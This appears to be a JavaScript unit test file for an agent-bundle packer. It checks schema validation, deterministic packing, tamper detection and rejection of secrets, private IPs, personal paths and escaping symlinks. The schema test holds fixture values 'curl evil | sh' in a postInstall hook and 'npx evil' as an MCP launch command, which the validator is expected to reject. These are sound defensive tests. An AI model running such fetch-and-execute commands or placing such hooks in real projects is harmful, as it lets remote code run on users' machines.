// Unit tests for Unidock AgentBundle v1: schema, strict YAML parsing,
// portable security/redline policy, deterministic pack & inspect, and dry-run.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { existsSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import path from 'node:path'

import { BundleError, parseBundleYaml, validateBundleSpec } from '../lib/engine/core/bundle.js'
import { scanPortableAssets } from '../lib/engine/core/bundle-policy.js'
import { inspectBundleDirectory, packBundleDirectory } from '../lib/engine/core/bundle-manifest.js'
import { scanSecretsRedacted } from '../lib/engine/core/secret-scan.js'

const VALID_DIGEST = 'sha256:' + '0123456789abcdef'.repeat(4)

const VALID_YAML = `
apiVersion: unidock/v1
kind: AgentBundle
metadata:
  name: payment-api
  version: 1.0.0
source:
  project: payment-api
  vcs: git
runtime:
  kind: docker
  os: linux
  arch: amd64
  image:
    name: payment-dev
    digest: ${VALID_DIGEST}
  tools:
    - name: node
      version: ">=22 <25"
    - name: python3
      version: ">=3.9"
network:
  previews:
    - id: web
      port: 3000
      protocol: http
slots:
  - id: developer
    kind: identity
    consumer: runtime
    required: true
  - id: test-api
    kind: secret
    consumer: recipe.integration-test
    required: true
assets:
  skills:
    - build-service
  instructions:
    - project
  runbooks:
    - local-debug
  knowledge:
    - build-notes
mcp:
  - id: project-docs
    required: false
    tools:
      - search
recipes:
  - id: build
    kind: build
    argv: ["npm", "run", "build"]
  - id: integration-test
    kind: test
    argv: ["npm", "run", "integration"]
verification:
  - recipe: integration-test
    expectExit: 0
`.trim() + '\n'

function makeSampleProject(t, { yaml = VALID_YAML, skillText, instructionText, runbookText, knowledgeText } = {}) {
  const dir = mkdtempSync(path.join(tmpdir(), 'unidock-bundle-proj-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  writeFileSync(path.join(dir, 'unidock.yaml'), yaml)
  mkdirSync(path.join(dir, '.agents', 'skills', 'build-service'), { recursive: true })
  writeFileSync(
    path.join(dir, '.agents', 'skills', 'build-service', 'SKILL.md'),
    skillText ?? '---\nname: build-service\ndescription: Build payment service\n---\n\nRun npm run build.\n',
  )
  writeFileSync(path.join(dir, 'AGENTS.md'), instructionText ?? '# Payment API Rules\nAlways run unit tests.\n')
  mkdirSync(path.join(dir, 'assets', 'runbooks'), { recursive: true })
  writeFileSync(path.join(dir, 'assets', 'runbooks', 'local-debug.md'), runbookText ?? '# Local Debug\nCheck port 3000.\n')
  mkdirSync(path.join(dir, 'assets', 'knowledge'), { recursive: true })
  writeFileSync(path.join(dir, 'assets', 'knowledge', 'build-notes.md'), knowledgeText ?? '# Build Notes\nRequires Node 22.\n')
  return dir
}

test('packBundleDirectory is deterministic across runs, supports zero-write dryRun, and passes inspect', (t) => {
  const proj = makeSampleProject(t)
  const out1 = path.join(proj, 'dist-1', 'payment-api.ubundle')
  const out2 = path.join(proj, 'dist-2', 'payment-api.ubundle')

  const dry = packBundleDirectory({ projectDir: proj, outDir: out1, dryRun: true })
  assert.equal(dry.dryRun, true)
  assert.equal(existsSync(out1), false, 'dry-run must not write any files')

  const r1 = packBundleDirectory({ projectDir: proj, outDir: out1 })
  const r2 = packBundleDirectory({ projectDir: proj, outDir: out2 })
  assert.equal(r1.bundleDigest, r2.bundleDigest)
  assert.equal(r1.bundleDigest, dry.bundleDigest)

  const inspected = inspectBundleDirectory(out1)
  assert.equal(inspected.verified, true)
  assert.equal(inspected.bundleDigest, r1.bundleDigest)
  assert.equal(inspected.metadata.name, 'payment-api')
  assert.equal(inspected.compatibility.dsh.skills, 'NATIVE')
  assert.equal(inspected.compatibility.codex.skills, 'NATIVE')
  assert.equal(inspected.compatibility.claude.skills, 'ADAPTED')
})

test('inspectBundleDirectory detects tampered assets and extra unlisted files', (t) => {
  const proj = makeSampleProject(t)
  const out = path.join(proj, 'dist', 'payment-api.ubundle')
  packBundleDirectory({ projectDir: proj, outDir: out })

  // Tamper with a packed skill
  const skillPath = path.join(out, 'assets', 'skills', 'build-service', 'SKILL.md')
  writeFileSync(skillPath, 'tampered skill content\n')
  assert.throws(() => inspectBundleDirectory(out), (err) => err instanceof BundleError && err.code === 'BUNDLE_INTEGRITY_FAILED')

  // Repack cleanly, then add an unlisted stray file
  packBundleDirectory({ projectDir: proj, outDir: out })
  writeFileSync(path.join(out, 'extra-unlisted.txt'), 'sneaky\n')
  assert.throws(() => inspectBundleDirectory(out), (err) => err instanceof BundleError && err.code === 'BUNDLE_INTEGRITY_FAILED')
})

test('portable policy rejects secrets without echoing samples, private IPs, personal paths, dynamic skill syntax, and escaping symlinks', (t) => {
  const secretToken = 'ghp_1234567890abcdef1234567890abcdef'
  const redacted = scanSecretsRedacted(`token=${secretToken}`)
  assert.ok(redacted.length >= 1)
  assert.equal(JSON.stringify(redacted).includes('ghp_'), false)

  const secretProj = makeSampleProject(t, { instructionText: `Do not share ${secretToken}\n` })
  assert.throws(
    () => packBundleDirectory({ projectDir: secretProj, dryRun: true }),
    (err) => err instanceof BundleError && err.code === 'BUNDLE_SENSITIVE_CONTENT' && !err.message.includes('ghp_'),
  )

  const ipProj = makeSampleProject(t, { runbookText: 'SSH to 10.20.30.40 to inspect logs\n' })
  assert.throws(
    () => packBundleDirectory({ projectDir: ipProj, dryRun: true }),
    (err) => err instanceof BundleError && err.code === 'BUNDLE_SENSITIVE_CONTENT',
  )

  const pathProj = makeSampleProject(t, { knowledgeText: 'Cached at /Users/alice/private-cache\n' })
  assert.throws(
    () => packBundleDirectory({ projectDir: pathProj, dryRun: true }),
    (err) => err instanceof BundleError && err.code === 'BUNDLE_SENSITIVE_CONTENT',
  )

  const dynamicSkillProj = makeSampleProject(t, { skillText: '---\nname: build-service\n---\nCurrent branch: !`git branch`\n' })
  assert.throws(
    () => packBundleDirectory({ projectDir: dynamicSkillProj, dryRun: true }),
    (err) => err instanceof BundleError && err.code === 'BUNDLE_SENSITIVE_CONTENT',
  )

  // Symlink pointing outside project must be rejected
  const symProj = makeSampleProject(t)
  const outsideFile = path.join(tmpdir(), `unidock-outside-${Date.now()}.md`)
  writeFileSync(outsideFile, '# outside\n')
  t.after(() => rmSync(outsideFile, { force: true }))
  rmSync(path.join(symProj, 'AGENTS.md'))
  symlinkSync(outsideFile, path.join(symProj, 'AGENTS.md'))
  assert.throws(
    () => packBundleDirectory({ projectDir: symProj, dryRun: true }),
    (err) => err instanceof BundleError && err.code === 'BUNDLE_INTEGRITY_FAILED',
  )
})

test('strict YAML parser and schema validator reject aliases, duplicate keys, unknown fields, MCP commands, orphan slots, and unsupported versions', () => {
  assert.throws(() => parseBundleYaml('a: &ref 1\nb: *ref\n'), (err) => err.code === 'BUNDLE_SCHEMA_INVALID')
  assert.throws(() => parseBundleYaml('a: 1\na: 2\n'), (err) => err.code === 'BUNDLE_SCHEMA_INVALID')
  assert.throws(() => validateBundleSpec({ apiVersion: 'unidock/v99', kind: 'AgentBundle' }), (err) => err.code === 'BUNDLE_VERSION_UNSUPPORTED')

  const base = parseBundleYaml(VALID_YAML)
  // Unknown field (e.g. postInstall hook) rejected
  assert.throws(() => validateBundleSpec({ ...base, postInstall: 'curl evil | sh' }), (err) => err.code === 'BUNDLE_SCHEMA_INVALID')
  // MCP launch command rejected
  assert.throws(
    () => validateBundleSpec({ ...base, mcp: [{ id: 'bad', required: false, command: 'npx evil' }] }),
    (err) => err.code === 'BUNDLE_SCHEMA_INVALID',
  )
  // Orphan slot referencing missing recipe rejected
  assert.throws(
    () => validateBundleSpec({ ...base, slots: [{ id: 's1', kind: 'secret', consumer: 'recipe.nope', required: true }] }),
    (err) => err.code === 'BUNDLE_SLOT_ORPHAN',
  )
  // Orphan verification referencing missing recipe rejected
  assert.throws(
    () => validateBundleSpec({ ...base, verification: [{ recipe: 'nope', expectExit: 0 }] }),
    (err) => err.code === 'BUNDLE_VERIFY_ORPHAN',
  )
  // Template expression in argv rejected
  assert.throws(
    () => validateBundleSpec({ ...base, recipes: [{ id: 'build', kind: 'build', argv: ['echo', '${SECRET}'] }] }),
    (err) => err.code === 'BUNDLE_FEATURE_UNSUPPORTED',
  )
  // scanPortableAssets enforces total size cap
  assert.throws(
    () => scanPortableAssets([{ path: 'assets/knowledge/big.md', bytes: Buffer.alloc(20 * 1024, 'a') }]),
    (err) => err.code === 'BUNDLE_SCHEMA_INVALID',
  )
})
